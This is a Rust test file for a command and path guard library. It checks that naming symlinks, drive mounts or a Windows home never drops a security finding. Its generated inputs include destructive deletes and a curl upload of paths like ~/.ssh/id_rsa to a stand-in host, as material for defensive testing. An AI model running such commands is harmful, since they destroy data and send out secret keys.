//! Naming what only the disk can say never makes an answer less serious.
//!
//! A caller may name links (`Paths::with_links`), drive mounts
//! (`Paths::with_drive_mounts`) or a Windows home (`Paths::with_windows_home`).
//! That tells the guards where a path lands. It never takes a finding away.
//!
//! Every finding an input gets with nothing named, it still gets with links
//! named. Every finding it gets with mounts named, it still gets with links
//! named beside them. This holds in every guard:
//! - each rule of the file guard's reads and writes, of the shell guard's lines
//!   and of the script guard's code;
//! - the shell's effect is never less cautious;
//! - a `file:` URL whose reason names a sensitive or protected place, not only
//!   a key, still names one.
//!
//! The inputs are every case of each guard's case files, on the machine the
//! case names when it is a sample one. They also include a fixed generated set
//! of paths, built from the names the hostile links and mounts below use. Each
//! path is read, written, deleted and sent.
//!
//! The machines name links a caller may get wrong or an attacker may plant:
//! - a key's folder linked into the workspace;
//! - the workspace linked from beside the home directory;
//! - the repository's history and a startup folder linked out of it;
//! - links that loop;
//! - one link with an empty target, one the caller could not read, one named
//!   with a bracket, and one at a mount's folder.
//!
//! They also name mounts that make the most of a path a drive, with a Windows
//! home.

#![cfg(all(
    feature = "shell",
    feature = "file",
    feature = "url",
    feature = "script"
))]
#![allow(
    clippy::disallowed_methods,
    clippy::disallowed_macros,
    reason = "this test reads the repository's own case files, which no guard may do"
)]

use milo_guards_testkit::cases as format;

use std::collections::BTreeSet;
use std::path::Path;

use format::Word;
use milo_guards::file::{self, Access};
use milo_guards::script::{self, Language};
use milo_guards::shell::{self, Shell};
use milo_guards::shell::{Effect, Reach};
use milo_guards::{url, Assessment, Link, Paths, RuleName};

fn posix() -> Paths {
    Paths::new("/home/me/work/repo", "/home/me", ["/home/me/work/repo"])
}

fn windows() -> Paths {
    Paths::new(
        r"C:\Users\me\dev\repo",
        r"C:\Users\me",
        [r"C:\Users\me\dev\repo"],
    )
}

/// Returns a POSIX machine's links that make what matters look harmless, and
/// back.
fn posix_links() -> Vec<Link> {
    let repo = "/home/me/work/repo";
    vec![
        Link::new("/home/me/.ssh", format!("{repo}/x")),
        Link::new("/home/me/current", repo),
        Link::new(format!("{repo}/.git"), "/tmp/g"),
        Link::new(format!("{repo}/.vscode"), "/tmp/v"),
        Link::new(format!("{repo}/keys"), "/home/me/.ssh"),
        Link::new(format!("{repo}/p/lnk"), "/home/me/.ssh/sub"),
        Link::new(format!("{repo}/a"), "b"),
        Link::new(format!("{repo}/b"), "a"),
        Link::new(format!("{repo}/e"), ""),
        Link::unknown(format!("{repo}/u")),
        Link::new(format!("{repo}/up"), ".."),
        Link::new("/etc", "/tmp/etc"),
        Link::new("/mnt", "/media"),
        Link::new("/home/me/work", "/data/work"),
        Link::new(format!("{repo}/[x]"), "/tmp"),
        Link::new("", ""),
    ]
}

/// Returns a Windows machine's links, of the same kinds.
fn windows_links() -> Vec<Link> {
    let repo = r"C:\Users\me\dev\repo";
    vec![
        Link::new(r"C:\Users\me\.ssh", format!(r"{repo}\x")),
        Link::new(format!(r"{repo}\.git"), r"C:\Windows\Temp\g"),
        Link::new(format!(r"{repo}\keys"), r"C:\Users\me\.ssh"),
        Link::new(format!(r"{repo}\j"), format!(r"{repo}\a\b\c")),
        Link::new(format!(r"{repo}\a"), "b"),
        Link::new(format!(r"{repo}\b"), "a"),
        Link::new(format!(r"{repo}\e"), ""),
        Link::new(format!(r"{repo}\s"), r"\\server\share"),
        Link::new(r"\\server\share\x", r"C:\Users\me"),
        Link::new(r"C:\Users\me\dev", r"D:\dev"),
    ]
}

/// Returns a POSIX machine with every mount that makes a path a drive.
///
/// The mounts are WSL's, one at the root, one at the workspace and one above
/// it. A Windows home is named too.
fn mounted_posix() -> Paths {
    posix()
        .with_drive_mounts(["/mnt", "/", "/home/me/work/repo", "/home/me", "/home", ""])
        .with_windows_home(r"C:\Users\me")
}

/// Returns a Windows machine with Git Bash's, Cygwin's and WSL's mounts.
fn mounted_windows() -> Paths {
    windows().with_drive_mounts(["/", "/cygdrive", "/mnt", r"C:\x"])
}

/// Returns the four machines an input is judged on.
///
/// They are: nothing named, the links alone, the mounts alone, and the mounts
/// with the links. They are made once, so the tree of the links is built once
/// and kept, as a caller's is.
fn machines(on_windows: bool) -> &'static [Paths; 4] {
    static POSIX: std::sync::OnceLock<[Paths; 4]> = std::sync::OnceLock::new();
    static WINDOWS: std::sync::OnceLock<[Paths; 4]> = std::sync::OnceLock::new();
    if on_windows {
        WINDOWS.get_or_init(made_windows)
    } else {
        POSIX.get_or_init(made_posix)
    }
}

/// Returns the Windows machines: plain, with links, with drive mounts, and with
/// both.
fn made_windows() -> [Paths; 4] {
    [
        windows(),
        windows().with_links(windows_links()),
        mounted_windows(),
        mounted_windows().with_links(windows_links()),
    ]
}

/// Returns the POSIX machines: plain, with links, with drive mounts, and with
/// both.
fn made_posix() -> [Paths; 4] {
    [
        posix(),
        posix().with_links(posix_links()),
        mounted_posix(),
        mounted_posix().with_links(posix_links()),
    ]
}

/// Returns the records of every case file of `krate`.
fn records(krate: &str) -> Result<Vec<format::Record>, String> {
    let folder = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join(krate)
        .join("tests/cases");
    let mut names: Vec<_> = std::fs::read_dir(&folder)
        .map_err(|why| format!("{}: {why}", folder.display()))?
        .filter_map(Result::ok)
        .map(|entry| entry.path())
        .filter(|path| path.extension().is_some_and(|ext| ext == "cases"))
        .collect();
    names.sort();
    let mut records = Vec::new();
    for path in names {
        let source =
            std::fs::read_to_string(&path).map_err(|why| format!("{}: {why}", path.display()))?;
        records
            .extend(format::parse(&path.to_string_lossy(), &source).map_err(|why| why.join("\n"))?);
    }
    Ok(records)
}

/// Returns the kind of a case and the sample machine it is judged on.
///
/// It does so for a case that names no machine or a sample one.
fn kind_of(record: &format::Record, windows_kinds: &[&str]) -> Option<(String, bool)> {
    let text = record.text.as_ref()?;
    let _ = text;
    let (kind, machine) = match record.words.first()? {
        Word::Bare(first) => match first.split_once('@') {
            Some((kind, machine)) => (kind.to_string(), Some(machine.to_string())),
            None => (first.clone(), None),
        },
        Word::Field(..) => (String::new(), None),
    };
    let windows = match machine.as_deref() {
        None => windows_kinds.contains(&kind.as_str()),
        Some("posix" | "macos") => false,
        Some("windows") => true,
        Some(_) => return None,
    };
    Some((kind, windows))
}

/// Whether a `file:` URL's reason names a place by what it is.
///
/// A place named only by where it is does not count.
///
/// It does when it holds any words but those of a place that is only its
/// position. Such places are in, beyond or holding the workspace or the home
/// directory, a top-level or system folder, a disk's root, or a temporary
/// folder.
fn telling(reason: &str) -> bool {
    use milo_guards_core::{Place, TopKind};
    let plain = [
        Place::Inside,
        Place::Temp { exact: true },
        Place::Temp { exact: false },
        Place::Null,
        Place::Workspace { exact: true },
        Place::Workspace { exact: false },
        Place::Home { exact: true },
        Place::Home { exact: false },
        Place::Top(TopKind::TopLevel),
        Place::Top(TopKind::System),
        Place::Top(TopKind::DiskRoot),
        Place::Disk,
        Place::Outside,
        Place::Unknown,
    ];
    reason != "reads a file from another machine"
        && !plain
            .iter()
            .any(|place| reason == format!("reads {}", place.words()))
}

/// Returns the rules an answer finds, by their wire names.
fn rules<R: RuleName>(assessment: &Assessment<R>) -> BTreeSet<String> {
    assessment
        .findings()
        .iter()
        .map(|finding| finding.rule.name().to_string())
        .collect()
}

/// Returns the shell's answer for `line`: each rule found, and its effect's
/// caution.
///
/// The effect is one word for each step up to it, so a less cautious effect is
/// a word lost.
fn shell_answer(line: &str, shell: Shell, paths: &Paths) -> BTreeSet<String> {
    let mut answer = rules(&shell::judge(line, shell, paths));
    let rank = match shell::effect(line, shell, paths) {
        Effect::ReadsOnly(Reach::Workspace) => 0,
        Effect::ReadsOnly(Reach::Beyond) => 1,
        Effect::Changes => 2,
        Effect::Unknown => 3,
    };
    answer.extend((0..=rank).map(|step| format!("effect at least {step}")));
    answer
}

/// Returns where `locate` disagrees with `judge` for `line`, on each of the
/// four machines.
///
/// The machines have nothing named, the links, the mounts, or both. The line is
/// also judged on the paths as spelled, and with the mounts alone. Those
/// readings must give the same findings, in the same order. Each finding keeps
/// a range inside the line, on its characters.
fn located_apart(what: &str, line: &str, shell: Shell, on_windows: bool) -> Option<String> {
    machines(on_windows).iter().find_map(|paths| {
        let located = shell::locate(line, shell, paths);
        let found: Vec<_> = located.iter().map(|at| at.finding.clone()).collect();
        let classified = shell::judge(line, shell, paths);
        let outside = located
            .iter()
            .any(|at| line.get(at.range.clone()).is_none());
        (found != classified.findings() || outside)
            .then(|| format!("{what}: locate and judge disagree on {paths:?}"))
    })
}

/// Returns one input judged on each of the four machines, with what was lost.
///
/// It is `None` when two things hold. Every word of the answer with nothing
/// named is in the answers with the links named and with the mounts named.
/// Every word of the answer with the mounts named is in the answer with the
/// links named beside them.
fn compare(
    what: &str,
    judge: &dyn Fn(&Paths) -> BTreeSet<String>,
    on_windows: bool,
) -> Option<String> {
    let [plain, linked, mounted, both] = machines(on_windows);
    let (plain, linked, mounted, both) = (judge(plain), judge(linked), judge(mounted), judge(both));
    let lost: Vec<&String> = plain.difference(&linked).collect();
    let lost_to_mounts: Vec<&String> = plain.difference(&mounted).collect();
    let lost_mounted: Vec<&String> = mounted.difference(&both).collect();
    (!lost.is_empty() || !lost_to_mounts.is_empty() || !lost_mounted.is_empty()).then(|| {
        format!(
            "{what}: with links named, lost {lost:?}; with mounts named, lost \
             {lost_to_mounts:?}; with links beside mounts, lost {lost_mounted:?}"
        )
    })
}

#[test]
fn every_finding_of_every_case_stays_with_links_named() {
    let mut wrong = Vec::new();
    let mut compared = 0_usize;
    let cases = records("file").expect("the case files are readable");
    compared += file_cases(cases, &mut wrong);
    let cases = records("shell").expect("the case files are readable");
    compared += shell_cases(cases, &mut wrong);
    let cases = records("script").expect("the case files are readable");
    compared += script_cases(cases, &mut wrong);
    let cases = records("url").expect("the case files are readable");
    compared += url_cases(cases, &mut wrong);
    assert!(compared > 15_000, "only {compared} cases were compared");
    assert!(
        wrong.is_empty(),
        "{} of {compared}:\n{}",
        wrong.len(),
        wrong.join("\n")
    );
}

/// Returns the file guard's cases: `read PATH` and `write PATH`.
///
/// Adds what each of `cases` says wrongly to `wrong`, and gives how many
/// it compared.
fn file_cases(cases: Vec<format::Record>, wrong: &mut Vec<String>) -> usize {
    let mut compared = 0_usize;
    for record in cases {
        let Some((kind, windows)) = kind_of(&record, &[]) else {
            continue;
        };
        let access = match kind.as_str() {
            "read" => Access::Read,
            "write" => Access::Write,
            _ => continue,
        };
        let path = record.text.clone().unwrap_or_default();
        compared += 1;
        wrong.extend(compare(
            &format!("{}: {kind} {path}", record.origin),
            &|paths| rules(&file::judge(access, &path, paths)),
            windows,
        ));
    }
    compared
}

/// Returns the shell guard's cases: every line of a sample machine.
///
/// Adds what each of `cases` says wrongly to `wrong`, and gives how many
/// it compared.
fn shell_cases(cases: Vec<format::Record>, wrong: &mut Vec<String>) -> usize {
    let mut compared = 0_usize;
    for record in cases {
        let Some((kind, windows)) = kind_of(&record, &["powershell", "cmd"]) else {
            continue;
        };
        let shell = match kind.as_str() {
            "posix" => Shell::Posix,
            "powershell" => Shell::PowerShell,
            "cmd" => Shell::Cmd,
            _ => continue,
        };
        let line = record.text.clone().unwrap_or_default();
        compared += 1;
        wrong.extend(compare(
            &format!("{}: {line}", record.origin),
            &|paths| shell_answer(&line, shell, paths),
            windows,
        ));
        wrong.extend(located_apart(
            &format!("{}: {line}", record.origin),
            &line,
            shell,
            windows,
        ));
    }
    compared
}

/// Returns the script guard's cases: every piece of code.
///
/// Adds what each of `cases` says wrongly to `wrong`, and gives how many
/// it compared.
fn script_cases(cases: Vec<format::Record>, wrong: &mut Vec<String>) -> usize {
    let mut compared = 0_usize;
    for record in cases {
        let Some((kind, windows)) = kind_of(&record, &[]) else {
            continue;
        };
        let language = match kind.as_str() {
            "python" => Language::Python,
            "javascript" => Language::JavaScript,
            "ruby" => Language::Ruby,
            _ => continue,
        };
        let code = record.text.clone().unwrap_or_default();
        compared += 1;
        wrong.extend(compare(
            &format!("{}: {code}", record.origin),
            &|paths| rules(&script::judge(language, &code, paths)),
            windows,
        ));
    }
    compared
}

/// Returns the URL guard's cases.
///
/// A `file:` URL always has a finding; its reason is the place's, so a key
/// is still a key, and every rule stays.
///
/// Adds what each of `cases` says wrongly to `wrong`, and gives how many
/// it compared.
fn url_cases(cases: Vec<format::Record>, wrong: &mut Vec<String>) -> usize {
    let mut compared = 0_usize;
    for record in cases {
        let Some(text) = record.text.clone() else {
            continue;
        };
        if !text.trim_start().to_ascii_lowercase().starts_with("file:") {
            continue;
        }
        let windows =
            matches!(record.words.first(), Some(Word::Bare(first)) if first == "@windows");
        compared += 1;
        wrong.extend(compare(
            &format!("{}: {text}", record.origin),
            &|paths| {
                let found = url::judge(&text, paths);
                let mut answer = rules(&found);
                if found.findings().iter().any(|finding| {
                    finding.reason.starts_with("reads your") || finding.reason.contains("password")
                }) {
                    answer.insert("reads a key".to_string());
                }
                if found
                    .findings()
                    .iter()
                    .any(|finding| telling(&finding.reason))
                {
                    answer.insert("names a sensitive place".to_string());
                }
                answer
            },
            windows,
        ));
    }
    compared
}

use milo_guards_testkit::lcg::Lcg;

/// The pieces a generated POSIX path is made of.
const POSIX_PIECES: [&str; 32] = [
    "~",
    "/",
    "..",
    ".",
    "keys",
    "a",
    "u",
    "up",
    "x",
    "p/lnk",
    "current",
    "[x]",
    "/etc",
    "/home/me/work",
    "c",
    "C",
    "d",
    "Users",
    "me",
    "Windows",
    "Temp",
    ".ssh",
    "id_rsa",
    ".git",
    "config",
    "*",
    "?",
    "[cd]",
    "**",
    "/mnt/c",
    "/c",
    "/home/me/work/repo/c",
];

/// The pieces a generated Windows path is made of.
const WINDOWS_PIECES: [&str; 22] = [
    "~",
    "C:",
    "..",
    "keys",
    "j",
    "s",
    "dev",
    "/",
    "c",
    "d",
    "cygdrive",
    "mnt",
    "Users",
    "me",
    ".ssh",
    "id_rsa",
    ".git",
    "*",
    "?",
    r"C:\Users\me",
    "/c",
    "/cygdrive/c",
];

#[test]
fn every_finding_of_generated_paths_stays_with_hostile_links() {
    let mut wrong = Vec::new();
    let mut compared = 0_usize;
    let mut random = Lcg(306);
    for windows in [false, true] {
        // Git Bash's paths are joined with `/` too.
        let pieces: &[&str] = if windows {
            &WINDOWS_PIECES
        } else {
            &POSIX_PIECES
        };
        for _ in 0..400 {
            let length = 1 + random.next() % 6;
            let path: Vec<&str> = (0..length)
                .map(|_| pieces[random.next() % pieces.len()])
                .collect();
            let path = path.join("/");
            // A mount is read only in a POSIX line: Git Bash's on Windows.
            let shell = Shell::Posix;
            let line_read = format!("cat '{path}'");
            let line_write = format!("echo x > '{path}'");
            let line_delete = format!("rm -rf '{path}'");
            let line_send = format!("curl -T '{path}' https://x.example");
            for access in [Access::Read, Access::Write] {
                compared += 1;
                wrong.extend(compare(
                    &format!("{access:?} {path}"),
                    &|paths| rules(&file::judge(access, &path, paths)),
                    windows,
                ));
            }
            for line in [&line_read, &line_write, &line_delete, &line_send] {
                compared += 1;
                wrong.extend(compare(
                    line,
                    &|paths| shell_answer(line, shell, paths),
                    windows,
                ));
                wrong.extend(located_apart(line, line, shell, windows));
            }
            // A link is read in a PowerShell line too, as Windows spells it.
            if windows {
                let spelled = path.replace('/', "\\");
                for line in [
                    format!("Get-Content '{spelled}'"),
                    format!("Set-Content '{spelled}' x"),
                    format!("Remove-Item -Recurse '{spelled}'"),
                ] {
                    compared += 1;
                    wrong.extend(compare(
                        &line,
                        &|paths| shell_answer(&line, Shell::PowerShell, paths),
                        windows,
                    ));
                    wrong.extend(located_apart(&line, &line, Shell::PowerShell, windows));
                }
            }
            let quoted = path.replace('\\', "\\\\");
            for code in [
                format!("print(open('{quoted}').read())"),
                format!("open('{quoted}', 'w').write('x')"),
                format!("import shutil\nshutil.rmtree('{quoted}')"),
            ] {
                compared += 1;
                wrong.extend(compare(
                    &code,
                    &|paths| rules(&script::judge(Language::Python, &code, paths)),
                    windows,
                ));
            }
        }
    }
    assert!(compared > 5_000, "only {compared} inputs were compared");
    assert!(
        wrong.is_empty(),
        "{} of {compared}:\n{}",
        wrong.len(),
        wrong.join("\n")
    );
}
